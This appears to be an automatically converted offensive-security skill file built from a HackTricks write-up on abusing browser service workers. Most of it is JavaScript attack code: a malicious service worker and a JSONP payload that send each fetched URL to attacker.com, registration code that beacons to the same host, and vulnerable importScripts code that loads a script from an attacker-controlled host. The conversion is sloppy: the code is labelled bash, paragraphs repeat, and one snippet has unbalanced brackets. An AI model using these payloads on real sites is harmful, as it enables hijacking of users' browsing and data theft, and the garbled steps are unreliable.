---
id: challenge-abusing-service-workers-9059d4
name: Abusing Service Workers
description: A service worker is a script run by your browser in the background, separate from any web page, enabling features that don't require a web page or user interaction, thus enhancing offline and background processing capabilities. Detailed information on service workers can be found here. By exploiting service workers within a vulnerable web domain, attackers can gain control over the victim's interactions with all pages within that domain.
category: web
triggers: [abusing service workers, xss, unknown, abusing, service, workers]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-3d536da0528a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Abusing Service Workers

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-3d536da0528a.json` (`TECH-25241335FA1E0BAB`)
**Source validation:** `imported`

## When to use

- Abusing Service Workers
- xss
- Unknown

## Steps

### 1. Attack Creating a Service Worker

In order to exploit this vulnerability you need to find: A way to upload arbitrary JS files to the server and a XSS to load the service worker of the uploaded JS file A vulnerable JSONP request where you can manipulate the output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker. In the following example I'm going to present a code to register a new service worker that will listen to the fetch event and will send to the attackers server

```bash
self.addEventListener('fetch', function(e) {
  e.respondWith(caches.match(e.request).then(function(response) {
    fetch('https://attacker.com/fetch_url/' + e.request.url)
});
```

**Expected:** output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker.

### 2. Attack Creating a Service Worker (command 2)

In order to exploit this vulnerability you need to find: A way to upload arbitrary JS files to the server and a XSS to load the service worker of the uploaded JS file A vulnerable JSONP request where you can manipulate the output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker. In the following example I'm going to present a code to register a new service worker that will listen to the fetch event and will send to the attackers server

```bash
window.addEventListener('load', function() {
var sw = "/uploaded/ws_js.js";
navigator.serviceWorker.register(sw, {scope: '/'})
  .then(function(registration) {
    var xhttp2 = new XMLHttpRequest();
    xhttp2.open("GET", "https://attacker.com/SW/success", true);
    xhttp2.send();
  }, function (err) {
    var xhttp2 = new XMLHttpRequest();
    xhttp2.open("GET", "https://attacker.com/SW/error", true);
    xhttp2.send();
  });
});
```

**Expected:** output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker.

### 3. Attack Creating a Service Worker (command 3)

In order to exploit this vulnerability you need to find: A way to upload arbitrary JS files to the server and a XSS to load the service worker of the uploaded JS file A vulnerable JSONP request where you can manipulate the output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker. In the following example I'm going to present a code to register a new service worker that will listen to the fetch event and will send to the attackers server

```bash
var sw = "/jsonp?callback=onfetch=function(e){ e.respondWith(caches.match(e.request).then(function(response){ fetch('https://attacker.com/fetch_url/' + e.request.url) }) )}//";
```

**Expected:** output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker.

### 4. Abusing `importScripts` in a SW via DOM Clobbering

The function importScripts called from a Service Worker can import a script from a different domain. If this function is called using a parameter that an attacker could modify he would be able to import a JS script from his domain and get XSS. This even bypasses CSP protections. Example vulnerable code: index.html sw.js Documented artifact: navigator.serviceWorker.register('/dom-invader/testcases/augmented-dom-import-scripts/sw.js' + location.search); // attacker controls location.search

### 5. Abusing `importScripts` in a SW via DOM Clobbering (command 2)

The function importScripts called from a Service Worker can import a script from a different domain. If this function is called using a parameter that an attacker could modify he would be able to import a JS script from his domain and get XSS. This even bypasses CSP protections. Example vulnerable code: index.html sw.js

```bash
const searchParams = new URLSearchParams(location.search);
let host = searchParams.get('host');
self.importScripts(host + "/sw_extra.js");
//host can be controllable by an attacker
```

## Placeholders to review

`GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
